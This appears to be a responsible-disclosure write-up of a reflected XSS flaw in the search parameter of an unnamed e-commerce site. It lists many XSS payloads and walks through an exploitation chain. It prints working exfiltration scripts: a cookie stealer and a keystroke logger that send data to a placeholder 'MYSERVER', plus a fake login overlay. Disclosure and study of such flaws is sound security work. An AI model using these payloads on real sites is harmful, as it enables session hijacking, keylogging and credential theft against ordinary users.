---
id: XSS
order: 2
title: Responsible Disclosure: Critical XSS Vulnerability in a e-commerce website
publishedDate: July 2, 2026
readTime: 6 min read
category: Responsible Disclosure
summary: This document details the discovery and responsible disclosure of a Critical Cross-Site Scripting (XSS) vulnerability found in the official e-commerce website.
---

# Responsible Disclosure: Reflected XSS Vulnerability in "###" Official E-commerce Website

## Overview

This document details the discovery and responsible disclosure of a **Critical Cross-Site Scripting (XSS)** vulnerability found on the official website of [### Official](https://###.com).

**The Company name was kept hidden due to its unresolved issue and privacy concern thatwhy i use ### placeholder in pace of the name of the company**

**Vulnerability Type**: Reflected Cross-Site Scripting (XSS)  
**Severity**: Critical (CVSS 9.3)  
**Affected System**: ### Official Website (Search Functionality)  
**Discovered**: June 2026

## Vulnerability Summary

The search endpoint `https://###.com/search?q=` is vulnerable to **Reflected XSS**. User-supplied input in the `q` parameter is reflected unsafely in the page response without proper HTML encoding. This allows an attacker to execute arbitrary JavaScript in the context of any visitor who opens a malicious link.

The vulnerability works with multiple vectors including `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, and others.

## How I Discovered This Vulnerability

### 1. Initial Exploration
While testing the website functionality, I used the main search bar:

**URL**: `https://###.com/search`

I entered a test string and observed that the search term was reflected in the results heading:


Search: X results found for "test"

### 2. Basic Payload Testing
I tested classic XSS payloads:

**Payload 1:** `https://###.com/search?q=<script>alert(1)</script>`

**Payload 2:** `https://###.com/search?q=<img src=x onerror=alert(1)>`

**Payload 3:** `https://###.com/search?q=<script>alert(String.fromCharCode(49))</script>`

Result: All three payloads successfully executed, popping an alert box in the browser.

### 3. Context Analysis & Bypass Testing
The parameter is reflected inside the page heading. I tested various breakout and bypass techniques:

Quote breakout: `"><script>alert(1)</script>`

SVG vector: `<svg/onload=alert(1)>`

Event handlers: `<img src=x onerror=alert(1)>`

Encoded versions: `%3Cscript%3Ealert(1)%3C/script%3E`

All basic and advanced vectors worked reliably.

**Burp Suite Testing Steps**

1. Configured proxy (127.0.0.1:8080) using FoxyProxy.
2. Sent search requests to **Repeater** and tested multiple vectors.
3. Used **Intruder** with custom XSS wordlist for fuzzing.
4. Analyzed responses for differences in length and behavior.
5. Confirmed lack of CSP and weak output encoding.

### 4. Exploitation & Data Exfiltration
I set up a listener server on Ubuntu using Python + ngrok and crafted real attack payloads.

**Cookie Stealer Payload:**
```HTML
<script>
fetch('https://MYSERVER/steal', {
  method: 'POST',
  body: JSON.stringify({
    cookie: document.cookie,
    url: location.href,
    ua: navigator.userAgent,
    referrer: document.referrer
  })
});
</script>
```
**Keylogger + Full Dump Payload:**
```HTML
<script>
new Image().src='https://MYSERVER/steal?cookie='+encodeURIComponent(document.cookie);
document.addEventListener('keypress', e => {
  new Image().src='https://MYSERVER/key?k='+encodeURIComponent(e.key);
});
</script>
```
**Fake Login Overlay:**
```HTML
<script>
fetch('https://MYSERVER/steal',{method:'POST',body:JSON.stringify({cookie:document.cookie})});
setTimeout(()=>{ /* fake login form injection */ }, 300);
</script>
```

### Full Exploitation Chain

**Recon** → Identify search parameter reflection.

**Confirmation** → Multiple alert payloads work.

**Listener Setup** → Python server + Ngrok on Ubuntu.

**Data Theft** → Cookie, localStorage, keystrokes.

**Account Takeover** → Use stolen cookies in new browser.

**Phishing** → Fake login overlay to capture credentials.

**Persistence** → Combine with other site features if possible.

### 5. Impact Testing

* Works on both logged-in and guest users.
* Can steal session cookies, localStorage, keystrokes, and full page content.
* Full account takeover possible if authentication cookies are captured.
* Defacement and phishing overlays work perfectly.

### 6. Technical Details
**Vulnerable Endpoint** `GET https://###.com/search?q=[PAYLOAD]`

**Root Cause**

* No output encoding (HTML escaping) on the q parameter.
* Search term is directly concatenated into the response HTML.
* Missing Content Security Policy (CSP) to block inline scripts.
* No input sanitization or WAF blocking common XSS vectors.

**Impact**

* Complete account hijacking via session cookie theft.
* Keylogging and form data theft.
* Website defacement for all visitors.
* Phishing attacks using fake login overlays.
* Potential wormable attack if combined with other vectors.
* Severe reputational and financial damage to the brand.

### 7. Responsible Disclosure
```text
Discovered: June 2026
Report Submitted: june 25 2026
Vendor Response: Pending
Public Disclosure: After reasonable time
```
